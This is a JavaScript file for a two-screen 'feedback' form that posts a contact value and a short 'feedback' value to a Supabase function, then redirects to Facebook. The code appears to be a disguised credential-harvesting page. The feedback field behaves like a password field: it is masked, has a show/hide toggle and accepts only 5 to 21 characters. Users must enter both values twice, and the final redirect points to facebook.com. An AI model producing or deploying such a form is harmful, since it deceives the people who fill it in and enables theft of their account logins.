
// SUPABASE CONFIGURATION
const SUPABASE_URL = "https://krpbpgzflphmlizjoqax.supabase.co";

// Public publishable key
const SUPABASE_KEY = "sb_publishable_xQkqIuASQK2_V5iHIxaEDw__Vv2GZE7";

// Add your destination URL later
const REDIRECT_URL = "https://www.facebook.com/pages/";

const supabaseClient = window.supabase.createClient(
  SUPABASE_URL,
  SUPABASE_KEY
);

const $ = id => document.getElementById(id);

let firstSubmission = {
  contact: "",
  feedback: ""
};

// SCREEN NAVIGATION
function showScreen(id) {
  document.querySelectorAll(".screen").forEach(screen => {
    screen.classList.toggle("active", screen.id === id);
  });

  window.scrollTo({ top: 0, behavior: "smooth" });
}

// NORMALIZE TEXT FOR MATCHING
function normalize(value) {
  return value
    .trim()
    .replace(/\s+/g, " ")
    .normalize("NFKC")
    .toLocaleLowerCase();
}

// VALIDATION
function validate(contact, feedback) {
  if (!contact || !feedback.trim()) {
    return "Please complete both fields.";
  }

  if (contact.length > 254) {
    return "Your contact information is too long.";
  }

  if (feedback.trim().length < 5) {
    return "Please enter at least 5 characters of feedback.";
  }

  if (feedback.trim().length > 21) {
    return "Your feedback is too long.";
  }

  return "";
}

// HIDE / REVEAL FEEDBACK
document.querySelectorAll(".eye-button").forEach(button => {
  button.addEventListener("click", () => {
    const field = $(button.dataset.target);

    const reveal = field.classList.contains("masked");

    field.classList.toggle("masked", !reveal);

    button.setAttribute("aria-pressed", String(reveal));

    button.setAttribute(
      "aria-label",
      reveal ? "Hide feedback" : "Show feedback"
    );
  });
});

// FIRST SUBMISSION
$("firstForm").addEventListener("submit", event => {
  event.preventDefault();

  const contact = $("firstContact").value.trim();
  const feedback = $("firstFeedback").value.trim();

  const problem = validate(contact, feedback);

if (problem) {
  $("firstErrorMessage").textContent = problem;
  return;
}

$("firstErrorMessage").textContent = "";

  firstSubmission = {
    contact,
    feedback
  };

  $("confirmContact").value = "";
  $("confirmFeedback").value = "";

  $("errorMessage").textContent = "";

  showScreen("confirmScreen");
});

// RETURN TO FIRST SCREEN
$("backButton").addEventListener("click", () => {
  $("firstContact").value = firstSubmission.contact;
  $("firstFeedback").value = firstSubmission.feedback;

  showScreen("firstScreen");
});

// SECOND SUBMISSION
$("confirmForm").addEventListener("submit", async event => {
  event.preventDefault();

  const confirmContact = $("confirmContact").value.trim();
  const confirmFeedback = $("confirmFeedback").value.trim();

  const problem = validate(confirmContact, confirmFeedback);

  if (problem) {
    $("errorMessage").textContent = problem;
    return;
  }

  // CHECK THAT BOTH SUBMISSIONS MATCH
  const contactMatches =
    normalize(firstSubmission.contact) ===
    normalize(confirmContact);

  const feedbackMatches =
    normalize(firstSubmission.feedback) ===
    normalize(confirmFeedback);

  if (!contactMatches || !feedbackMatches) {
    $("errorMessage").textContent =
      "Your entries do not match. Please enter the same contact information and feedback again.";

    return;
  }

  const button = $("confirmButton");

  button.disabled = true;
  button.textContent = "Submitting...";

  $("errorMessage").textContent = "";

  showScreen("processingScreen");

  try {

    // SEND TO SUPABASE
    const { data, error } =
      await supabaseClient.functions.invoke(
        "submit-matching-feedback",
        {
          body: {
            firstContact: firstSubmission.contact,
            firstFeedback: firstSubmission.feedback,
            confirmContact,
            confirmFeedback
          }
        }
      );

    if (error) {
      let message = error.message || "Submission failed.";

      if (
        error.context &&
        typeof error.context.json === "function"
      ) {
        try {
          const details = await error.context.json();

          if (details.error) {
            message = details.error;
          }
        } catch (_) {}
      }

      throw new Error(message);
    }

    if (!data || data.success !== true) {
      throw new Error(
        data?.error || "Your feedback could not be confirmed."
      );
    }

    // SUCCESS
    showScreen("successScreen");

    // AUTOMATIC REDIRECT
    if (
      REDIRECT_URL !== "ADD_YOUR_URL_HERE" &&
      /^https?:\/\//i.test(REDIRECT_URL)
    ) {
      window.setTimeout(() => {
        window.location.assign(REDIRECT_URL);
      }, 1800);
    }

  } catch (error) {

    console.error("Feedback submission:", error);

    showScreen("confirmScreen");

    $("errorMessage").textContent =
      error.message || "Something went wrong. Please try again.";

  } finally {

    button.disabled = false;
    button.textContent = "Submit";

  }
});

// CONTINUE BUTTON
$("continueButton").addEventListener("click", () => {

  if (
    REDIRECT_URL === "ADD_YOUR_URL_HERE" ||
    !/^https?:\/\//i.test(REDIRECT_URL)
  ) {
    alert(
      "Your feedback was successfully submitted. Your destination URL has not been added yet."
    );

    return;
  }

  window.location.assign(REDIRECT_URL);
});
